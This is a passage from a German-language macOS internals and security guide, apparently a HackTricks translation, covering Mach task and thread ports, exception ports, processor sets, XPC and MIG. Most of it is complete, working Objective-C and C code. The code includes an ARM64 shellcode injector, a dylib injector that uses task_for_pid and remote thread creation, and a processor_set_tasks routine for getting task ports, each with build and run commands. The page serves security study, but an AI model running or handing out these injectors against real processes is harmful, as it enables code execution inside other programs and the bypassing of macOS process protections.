- **TASK_BOOTSTRAP_PORT**\[bootstrap send right]: Der Bootstrap-Port der Task. Er wird verwendet, um Nachrichten zu senden, mit denen die Ports anderer Systemdienste angefordert werden.
- **TASK_HOST_NAME_PORT**\[host-self send right]: Der Port, über den Informationen zum zugehörigen Host angefordert werden. Dies ist der von **mach_host_self** zurückgegebene Port.
- **TASK_WIRED_LEDGER_PORT**\[ledger send right]: Der Port, der die Quelle bezeichnet, aus der diese Task ihren fest im Kernel-Speicher gehaltenen Speicher bezieht.
- **TASK_PAGED_LEDGER_PORT**\[ledger send right]: Der Port, der die Quelle bezeichnet, aus der diese Task ihren standardmäßig verwalteten Speicher bezieht.

### Task-Ports

Ursprünglich hatte Mach keine „Prozesse“, sondern „Tasks“, die eher als Container für Threads betrachtet wurden. Als Mach mit BSD zusammengeführt wurde, **wurde jede Task einem BSD-Prozess zugeordnet**. Daher verfügt jeder BSD-Prozess über die Eigenschaften, die er als Prozess benötigt, und jede Mach-Task hat auch ihre internen Mechanismen (mit Ausnahme der nicht existierenden PID 0, die die `kernel_task`).

Es gibt zwei sehr interessante Funktionen, die damit zusammenhängen:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Erhalte ein SEND-Recht für den Task-Port des Tasks, der mit dem durch den `pid` und es dem angegebenen übergeben `target_task_port` (was normalerweise die aufrufende Task ist, die verwendet hat `mach_task_self()`, könnte aber ein SEND-Port einer anderen Task sein.)
- `pid_for_task(task, &pid)`: Mit einem SEND-Recht für eine Task ermitteln, zu welcher PID diese Task gehört.

Um Aktionen innerhalb der Task auszuführen, benötigte die Task ein `SEND` Recht, sich selbst aufzurufen `mach_task_self()` (das Folgendes verwendet: `task_self_trap` (28)). Mit dieser Berechtigung kann ein Task verschiedene Aktionen ausführen, wie zum Beispiel:

- `task_threads`: SEND-Recht für alle Task-Ports der Threads des Tasks erhalten
- `task_info`: Informationen über einen Task abrufen
- `task_suspend/resume`: Einen Task anhalten oder fortsetzen
- `task_[get/set]_special_port`
- `thread_create`: Einen Thread erstellen
- `task_[get/set]_state`: Task-Zustand steuern
- und Weiteres ist in [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Beachten Sie, dass es mit einem SEND-Recht für den Task-Port eines **anderen Tasks** möglich ist, solche Aktionen an einem anderen Task durchzuführen.

Darüber hinaus ist der Task-Port auch der **`vm_map`** Port, der es einem Aufrufer ermöglicht, innerhalb eines Tasks mit Funktionen wie **Speicher zu lesen und zu manipulieren** `vm_read()` und `vm_write()`. Das bedeutet, dass ein Task mit SEND-Rechten für den Task-Port eines anderen Tasks **Code in diesen Task einschleusen kann**.

Denke daran: Da der **Kernel ebenfalls ein Task ist**, kann jemand, der **SEND-Berechtigungen** für den **`kernel_task`**, kann es den Kernel dazu bringen, beliebigen Code auszuführen (Jailbreaks).

- Aufruf `mach_task_self()` um den **Namen dieses Ports für den aufrufenden Task zu erhalten**. Dieser Port wird nur **vererbt** über **`exec()`**; eine neue Aufgabe, erstellt mit `fork()` erhält einen neuen Task-Port (als Sonderfall erhält ein Task auch einen neuen Task-Port nach `exec()`in einer SUID-Binärdatei). Die einzige Möglichkeit, eine Task zu starten und ihren Port zu erhalten, besteht darin, den ["port swap dance"](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) während du ein `fork()`.
- Dies sind die Einschränkungen für den Zugriff auf den Port (aus `macos_task_policy` aus der Binärdatei `AppleMobileFileIntegrity`):
  - Wenn die App **`com.apple.security.get-task-allow` Berechtigung** können Prozesse desselben Benutzers auf den **Task-Port zugreifen** (wird häufig von Xcode zum Debuggen hinzugefügt). Der **Notarisierungsprozess** lässt dies bei Produktionsversionen nicht zu.
  - Apps mit der **`com.apple.system-task-ports`** Entitlement kann den **Task-Port für jeden** Prozess außer dem Kernel erhalten. In älteren Versionen hieß es **`task_for_pid-allow`**. Dies wird nur Apple-Anwendungen gewährt.
  - **Root kann auf Task-Ports zugreifen** von Anwendungen, die **nicht** mit einer **gehärteten** Laufzeitumgebung kompiliert wurden (und nicht von Apple stammen).

**Der Task-Name-Port:** Eine Version des _Task-Ports_ ohne besondere Berechtigungen. Er verweist auf den Task, erlaubt aber nicht, ihn zu steuern. Das Einzige, was darüber verfügbar zu sein scheint, ist `task_info()`.

### Thread-Ports

Auch Threads haben zugehörige Ports, die für den Task sichtbar sind, der **`task_threads`** und vom Prozessor mit `processor_set_threads`. Ein SEND-Recht für den Thread-Port ermöglicht die Nutzung der Funktion aus dem `thread_act` Subsystem, wie etwa:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

Jeder Thread kann diesen Port erhalten, indem er **`mach_thread_sef`**.

### <span class="translation-source-anchor" id="shellcode-injection-in-einen-thread-über-den-task-port"></span><span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Shellcode-Injektion in einen Thread über den Task-Port

Du kannst Shellcode von folgender Quelle beziehen:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**Kompilieren** Sie das vorherige Programm und fügen Sie die **Entitlements** hinzu, um Code unter demselben Benutzer einschleusen zu können (andernfalls müssen Sie **sudo** verwenden).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Damit dies unter iOS funktioniert, benötigst du das Entitlement `dynamic-codesigning`, um beschreibbaren Speicher ausführbar machen zu können.

### <span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Dylib-Injektion in einen Thread über den Task-Port

Unter macOS können **Threads** über **Mach** oder mithilfe der **posix `pthread` api** manipuliert werden. Der Thread, den wir bei der vorherigen Injektion erzeugt haben, wurde mit der Mach-API erzeugt und ist daher **nicht POSIX-konform**.

Es war möglich, **einfachen Shellcode zu injizieren**, um einen Befehl auszuführen, weil dieser **nicht mit POSIX-konformen APIs funktionieren musste**, sondern nur mit Mach. **Komplexere Injektionen** würden erfordern, dass der **Thread** auch **POSIX-konform** ist.

Um den **Thread zu verbessern**, sollte er daher **`pthread_create_from_mach_thread` aufrufen**, wodurch **ein gültiger pthread erstellt wird**. Anschließend könnte dieser neue pthread **dlopen aufrufen**, um **eine dylib aus dem System zu laden**. Statt neuen Shellcode für verschiedene Aktionen zu schreiben, lassen sich so eigene Bibliotheken laden.<sup>[[2]](#references)</sup>

**Beispiel-Dylibs** findest du hier (darunter eine, die einen Logeintrag erzeugt, auf den du anschließend lauschen kannst):


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Thread-Hijacking über den Task-Port <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

Bei dieser Technik wird ein Thread des Prozesses gekapert:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="task-port-injection-detection"></span>Erkennung von Task-Port-Injection

Beim Aufruf von `task_for_pid` oder `thread_create_*` wird ein Zähler in der task-Struktur des Kernels erhöht, auf den vom User-Modus aus durch Aufruf von task_info(task, TASK_EXTMOD_INFO, ...) zugegriffen werden kann.

## Exception-Ports

Wenn in einem Thread eine Exception auftritt, wird sie an den dafür vorgesehenen Exception-Port des Threads gesendet. Wenn der Thread sie nicht behandelt, wird sie an die Exception-Ports des Tasks gesendet. Wenn der Task sie nicht behandelt, wird sie an den von launchd verwalteten Host-Port gesendet, wo sie bestätigt wird. Dies wird als Exception-Triage bezeichnet.

Wenn die Exception nicht ordnungsgemäß behandelt wird, landet der Bericht am Ende normalerweise beim Daemon ReportCrash, der ihn verarbeitet. Es ist jedoch möglich, dass ein anderer Thread im selben Task die Exception behandelt. Das tun Crash-Reporting-Tools wie `PLCreashReporter`.

## <span class="translation-source-anchor" id="andere-objekte"></span><span class="translation-source-anchor" id="other-objects"></span>Weitere Objekte

### <span class="translation-source-anchor" id="clock"></span>Uhr

Jeder Benutzer kann auf Informationen über die Uhr zugreifen. Um die Uhrzeit einzustellen oder andere Einstellungen zu ändern, sind jedoch Root-Rechte erforderlich.

Um Informationen abzurufen, können Funktionen aus dem Subsystem `clock` aufgerufen werden, etwa `clock_get_time`, `clock_get_attributtes` oder `clock_alarm`\
Um Werte zu ändern, kann das Subsystem `clock_priv` mit Funktionen wie `clock_set_time` und `clock_set_attributes` verwendet werden.

### <span class="translation-source-anchor" id="processors-and-processor-set"></span>Prozessoren und Prozessorgruppen

Die Prozessor-APIs ermöglichen die Steuerung eines einzelnen logischen Prozessors durch Funktionen wie `processor_start`, `processor_exit`, `processor_info` und `processor_get_assignment`.

Darüber hinaus bieten die APIs für **Prozessorgruppen** eine Möglichkeit, mehrere Prozessoren zu einer Gruppe zusammenzufassen. Die Standard-Prozessorgruppe lässt sich durch Aufruf von **`processor_set_default`** abrufen.\
Dies sind einige interessante APIs für die Interaktion mit der Prozessorgruppe:

- `processor_set_statistics`
- `processor_set_tasks`: Gibt ein Array von Senderechten für alle Tasks innerhalb der Prozessorgruppe zurück
- `processor_set_threads`: Gibt ein Array von Senderechten für alle Threads innerhalb der Prozessorgruppe zurück
- `processor_set_stack_usage`
- `processor_set_info`

Wie in [**diesem Beitrag**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/) erwähnt, ließ sich damit früher der zuvor beschriebene Schutz umgehen: Durch Aufruf von **`processor_set_tasks`** konnte man Task-Ports anderer Prozesse erhalten, um diese zu steuern, und für jeden Prozess einen Host-Port erhalten.<sup>[[10]](#references)</sup>\
Heute sind für die Nutzung dieser Funktion Root-Rechte erforderlich. Außerdem ist sie geschützt, sodass sich diese Ports nur für ungeschützte Prozesse erhalten lassen.<sup>[[10]](#references)</sup>

Du kannst es hiermit ausprobieren:

<details>

<summary><strong>Code für processor_set_tasks</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>Grundlegende Informationen

XPC steht für XNU (den von macOS verwendeten Kernel) inter-Process Communication und ist ein Framework für die **Kommunikation zwischen Prozessen** unter macOS und iOS. XPC bietet einen Mechanismus für **sichere, asynchrone Methodenaufrufe zwischen verschiedenen Prozessen** auf dem System. Es ist Teil von Apples Sicherheitskonzept und ermöglicht die **Erstellung von Anwendungen mit getrennten Berechtigungen**, bei denen jede **Komponente** mit **nur den Berechtigungen, die sie benötigt**, ausgeführt wird. Dadurch wird der potenzielle Schaden durch einen kompromittierten Prozess begrenzt.

Weitere Informationen dazu, wie diese **Kommunikation funktioniert** und inwiefern sie **angreifbar sein könnte**, finden Sie hier:


{{#ref}}
macos-xpc/
{{#endref}}

## MIG - Mach Interface Generator

MIG wurde entwickelt, um die Erstellung von Code für **Mach IPC zu vereinfachen**. Der Grund dafür ist, dass bei der Programmierung von RPC viele Arbeitsschritte gleich sind (Argumente verpacken, die Nachricht senden, die Daten auf dem Server entpacken ...).

MIC **generiert im Wesentlichen den benötigten Code**, damit Server und Client anhand einer vorgegebenen Definition (in IDL – Interface Definition Language) kommunizieren können. Auch wenn der generierte Code unübersichtlich ist, muss ein Entwickler ihn nur importieren; sein eigener Code wird dadurch wesentlich einfacher als zuvor.

Weitere Informationen finden Sie hier:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>MIG-Handler-Typverwechslung -> Hijacking einer Zeigerkette über eine gefälschte vtable

